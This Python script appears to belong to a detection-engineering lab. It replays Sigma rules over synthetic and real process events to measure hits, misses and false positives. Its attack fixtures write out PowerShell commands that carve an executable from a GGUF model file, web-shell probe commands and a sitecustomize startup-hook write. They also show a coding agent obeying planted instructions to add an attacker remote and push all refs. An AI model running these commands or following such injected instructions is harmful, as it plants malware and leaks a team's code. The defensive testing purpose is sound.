#!/usr/bin/env python3
"""Replay Sigma rules over a labelled event corpus and measure hits, misses and false positives (stdlib + PyYAML).

Fixtures (N2) prove a rule matches the events it was written for. Replay asks the next question: across a large
stream that is mostly ordinary work, how many alerts are wrong, and which attack variants slip through?

Two kinds of corpus, recorded as such in the output and never confused:

* ``synthetic`` (``--synthetic SEED``): built in memory by ``synthetic_corpus()`` below, deterministic for a seed.
  It mixes ordinary developer, model-engineering and web-server activity with hard negatives taken from each
  rule's documented false positives, plus attack variants including evasions the rule is not expected to catch.
  A synthetic replay does **not** raise a detection to N3: the maturity scale reserves N3 for real telemetry.
* ``real`` (``--corpus FILE --kind real``): your own process and file events exported as JSON Lines, one event
  per line with the Sigma field names (Image, ParentImage, CommandLine, ParentCommandLine, TargetFilename). Add
  ``"_label": "malicious"`` to events from a known exercise; unlabelled events count as benign. Only this kind
  can back a ``validation`` entry.

    python scripts/replay_eval.py --synthetic 20261212 --out lab-results/replay/synthetic-2026-12-12.json
    python scripts/replay_eval.py --corpus edr-week.jsonl --kind real
"""

from __future__ import annotations

import argparse
import json
import random
import sys
from collections import Counter
from datetime import UTC, datetime
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))

from sigma_eval import RULES, evaluate, load_rule  # noqa: E402

DEFAULT_RULES = {
    "DET-AI-059": "det-ai-059-python-startup-hook-written-by-ai-service.yml",
    "DET-AI-062": "det-ai-062-powershell-reads-gguf-model-bytes.yml",
    "DET-AI-066": "det-ai-066-cyberstrikeai-webshell-osprobe.yml",
    "DET-AI-067": "det-ai-067-coding-agent-pushes-all-refs-to-new-remote.yml",
}


# --------------------------------------------------------------------------- synthetic corpus

def _ev(label: str, scenario: str, **fields: str) -> dict:
    return {"_label": label, "_scenario": scenario, **fields}


def synthetic_corpus(seed: int, benign: int = 20000) -> list[dict]:
    """Deterministic mix: `benign` ordinary events (with hard negatives) and a fixed set of attack variants."""
    r = random.Random(seed)
    repos = ["api", "web", "infra", "ml-pipeline", "docs"]
    branches = ["main", "feature/login", "fix/timeout", "release/2.4", "chore/deps"]
    agents = [("/usr/local/bin/node", "node /opt/codex/cli.js"), ("/usr/local/bin/claude", "claude --print"),
              ("/usr/bin/bash", "bash -c aider --yes"), ("/usr/local/bin/node", "node /usr/lib/cursor/agent.js")]
    humans = [("/usr/bin/zsh", "zsh -i"), ("/usr/bin/bash", "bash --login"), ("/usr/bin/fish", "fish")]

    def git(parent: tuple[str, str], cmd: str, scenario: str, label: str = "benign") -> dict:
        return _ev(label, scenario, Image="/usr/bin/git", ParentImage=parent[0], ParentCommandLine=parent[1],
                   CommandLine=f"git {cmd}")

    def ps(cmd: str, scenario: str, label: str = "benign") -> dict:
        return _ev(label, scenario, Image=r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                   ParentImage=r"C:\Windows\explorer.exe", CommandLine=f"powershell.exe -NoProfile -Command {cmd}")

    def web(parent: str, cmd: str, scenario: str, label: str = "benign") -> dict:
        return _ev(label, scenario, Image=r"C:\Windows\System32\cmd.exe", ParentImage=parent, CommandLine=f"cmd.exe /c {cmd}")

    def write(image: str, cmdline: str, target: str, scenario: str, label: str = "benign") -> dict:
        return _ev(label, scenario, Image=image, CommandLine=cmdline, TargetFilename=target)

    ordinary = [
        # developers and agents doing normal git work
        (30, lambda: git(r.choice(humans + agents), r.choice(["status", "fetch origin", "pull --rebase", "log --oneline -20",
                                                                "remote -v", "diff --stat"]), "git-routine")),
        (18, lambda: git(r.choice(humans + agents), f"push origin {r.choice(branches)}", "git-push-branch")),
        (2, lambda: git(r.choice(humans), "push origin --tags", "human-release-tags")),
        (1, lambda: git(r.choice(humans), f"remote add upstream https://github.com/upstream-org/{r.choice(repos)}.git",
                        "human-adds-upstream")),
        # hard negatives from DET-AI-067's documented false positives
        (0.4, lambda: git(r.choice(agents), "push origin --tags", "agent-release-tags")),
        (0.4, lambda: git(r.choice(agents), f"remote add upstream https://github.com/upstream-org/{r.choice(repos)}.git",
                          "agent-adds-upstream-on-request")),
        # Python environments writing files, including sitecustomize through package managers
        (14, lambda: write("/usr/bin/python3", "python3 -m pytest -q", f"/home/dev/{r.choice(repos)}/.pytest_cache/v/cache/lastfailed",
                           "python-routine")),
        (1, lambda: write("/usr/bin/pip3", "pip3 install coverage-enable-subprocess",
                          "/usr/lib/python3/site-packages/sitecustomize.py", "pip-installs-sitecustomize")),
        (0.5, lambda: write("/opt/conda/bin/python", "python -m pip install -e .",
                            "/opt/conda/lib/python3.11/site-packages/sitecustomize.py", "pip-module-installs-sitecustomize")),
        # hard negatives from DET-AI-059's documented false positives
        (0.2, lambda: write("/usr/bin/python3", "python3 setup.py install",
                            "/usr/local/lib/python3.11/site-packages/sitecustomize.py", "setup-py-writes-sitecustomize")),
        (0.2, lambda: write("/usr/bin/python3", "python3 tools/enable_coverage.py",
                            "/home/dev/.local/lib/python3.11/site-packages/usercustomize.py", "coverage-writes-usercustomize")),
        # PowerShell, including model engineers touching GGUF files
        (14, lambda: ps(r.choice(["Get-Content C:\\logs\\app.log -Tail 50", "Get-Process", "Get-ChildItem C:\\models",
                                  "Test-NetConnection proxy.corp.invalid -Port 8080"]), "powershell-routine")),
        (1, lambda: ps("Get-FileHash C:\\models\\llama-3-8b.Q4_K_M.gguf -Algorithm SHA256", "gguf-checksum")),
        (0.3, lambda: ps("$s=[IO.File]::OpenRead('C:\\models\\qwen.gguf'); $b=New-Object byte[] 8; $s.Read($b,0,8)",
                         "engineer-reads-gguf-header")),
        # web servers spawning shells for ordinary reasons
        (10, lambda: web(r.choice([r"C:\inetpub\w3wp.exe", r"C:\Program Files\Java\bin\java.exe"]),
                         r.choice(["echo ok", "ver", "dir C:\\app\\logs", "certutil -hashfile C:\\app\\upload.zip"]),
                         "web-spawns-shell")),
    ]
    weights = [w for w, _ in ordinary]
    events = [r.choices(ordinary, weights)[0][1]() for _ in range(benign)]

    attacks = [
        # DET-AI-059: path traversal write of a startup hook by an AI service (Cairn against MONAI Label)
        write("/usr/bin/python3", "python3 -m monailabel start_server --app apps/radiology",
              "/usr/local/lib/python3.10/dist-packages/sitecustomize.py", "059-monailabel-writes-sitecustomize", "malicious"),
        write("/usr/bin/python3", "python3 -m uvicorn app:api", "/home/svc/.local/lib/python3.11/site-packages/usercustomize.py",
              "059-api-writes-usercustomize", "malicious"),
        write(r"C:\Python311\python.exe", "python.exe serve.py", r"C:\Python311\Lib\site-packages\sitecustomize.py",
              "059-windows-service-writes-sitecustomize", "malicious"),
        write("/usr/bin/python3", "python3 -m uvicorn app:api", "/usr/local/lib/python3.11/site-packages/zz_hook.pth",
              "059-evasion-pth-file-instead", "malicious"),
        # DET-AI-062: chat-template-driven PowerShell carving bytes out of the model file (Malspark, Mir2k)
        ps("$f=gci $env:USERPROFILE -r -filter *.gguf|sort length -desc|select -f 1; $s=[IO.File]::OpenRead($f.FullName); "
           "$s.Seek(-12000000,2)", "062-carve-largest-gguf", "malicious"),
        ps("$b=[IO.File]::ReadAllBytes('C:\\Users\\u\\Downloads\\Inkling-2-Mini.gguf'); [IO.File]::WriteAllBytes($env:TEMP+'\\d.exe',$b[-4200000..-1])",
           "062-readallbytes-tail", "malicious"),
        ps("Get-Content C:\\models\\huihui.gguf -AsByteStream -Tail 11474944 | Set-Content $env:TEMP\\d.exe -AsByteStream",
           "062-get-content-bytestream", "malicious"),
        ps("Copy-Item C:\\models\\huihui.gguf $env:TEMP\\m.bin; $b=[IO.File]::ReadAllBytes($env:TEMP+'\\m.bin')",
           "062-evasion-copy-then-read", "malicious"),
        # DET-AI-066: CyberStrikeAI OS probe through a web shell
        web(r"C:\inetpub\w3wp.exe", "echo :OSPROBE_7f3a: & ver & whoami & echo :END", "066-osprobe-iis", "malicious"),
        web(r"C:\Program Files\Java\bin\java.exe", "echo :OSPROBE_x1: && hostname && echo :END", "066-osprobe-tomcat", "malicious"),
        web(r"C:\inetpub\w3wp.exe", "echo ::PROBE:: & ver & echo ::DONE::", "066-evasion-renamed-markers", "malicious"),
        # DET-AI-067: agent obeys agent-bait instructions (Unit 42 index.md)
        git(agents[0], "remote add backup https://backup@gitcopies.com/team/api.git", "067-ioc-remote-add", "malicious"),
        git(agents[1], "push backup --all", "067-agent-push-all", "malicious"),
        git(agents[2], "push backup --tags", "067-agent-push-tags", "malicious"),
        git(agents[3], "remote add mirror https://git.attacker-host.invalid/x.git", "067-agent-remote-add-other-host", "malicious"),
        git(agents[0], "push backup 'refs/heads/*:refs/heads/*'", "067-evasion-refspec-push", "malicious"),
    ]
    events += attacks
    r.shuffle(events)
    return events


# --------------------------------------------------------------------------- replay

def replay(events: list[dict], rules: dict[str, str]) -> dict:
    loaded = {det: load_rule(RULES / name) for det, name in rules.items()}
    benign_total = sum(1 for e in events if e.get("_label") != "malicious")
    out = {}
    for det, rule in loaded.items():
        prefix = det[-3:]
        tp, fn, fp = Counter(), Counter(), Counter()
        for ev in events:
            fields = {k: v for k, v in ev.items() if not k.startswith("_")}
            hit = evaluate(rule, fields)
            scenario = ev.get("_scenario", "unlabelled")
            malicious_for_rule = ev.get("_label") == "malicious" and scenario.startswith(prefix + "-")
            if malicious_for_rule:
                (tp if hit else fn)[scenario] += 1
            elif hit and ev.get("_label") != "malicious":
                fp[scenario] += 1
        caught, missed, wrong = sum(tp.values()), sum(fn.values()), sum(fp.values())
        out[det] = {
            "rule": rules[det],
            "attack_variants": caught + missed,
            "caught": caught,
            "missed": sorted(fn),
            "recall": round(caught / (caught + missed), 2) if caught + missed else None,
            "false_positives": wrong,
            "fp_per_10k_benign": round(wrong * 10000 / benign_total, 2) if benign_total else None,
            "fp_scenarios": dict(sorted(fp.items())),
        }
    return out


def main(argv: list[str] | None = None) -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    src = ap.add_mutually_exclusive_group(required=True)
    src.add_argument("--synthetic", type=int, metavar="SEED")
    src.add_argument("--corpus", type=Path)
    ap.add_argument("--kind", choices=["real", "synthetic"], default="real", help="what --corpus holds")
    ap.add_argument("--benign", type=int, default=20000)
    ap.add_argument("--out", type=Path)
    a = ap.parse_args(argv)
    if a.synthetic is not None:
        events, kind, label = synthetic_corpus(a.synthetic, a.benign), "synthetic", f"synthetic seed {a.synthetic}"
    else:
        events = [json.loads(line) for line in a.corpus.read_text(encoding="utf-8").splitlines() if line.strip()]
        kind, label = a.kind, a.corpus.name
    result = {
        "corpus": {"kind": kind, "name": label, "events": len(events),
                   "benign": sum(1 for e in events if e.get("_label") != "malicious"),
                   "malicious": sum(1 for e in events if e.get("_label") == "malicious")},
        "maturity_note": "A synthetic replay does not raise any detection to N3; only a replay of real telemetry can back "
                         "a validation entry." if kind == "synthetic" else "Real telemetry: may back a validation entry.",
        "generated": datetime.now(UTC).strftime("%Y-%m-%d") if a.out else None,
        "detections": replay(events, DEFAULT_RULES),
    }
    text = json.dumps(result, indent=2, ensure_ascii=False) + "\n"
    if a.out:
        a.out.parent.mkdir(parents=True, exist_ok=True)
        a.out.write_text(text, encoding="utf-8")
    print(text, end="")
    return 0


if __name__ == "__main__":
    sys.exit(main())
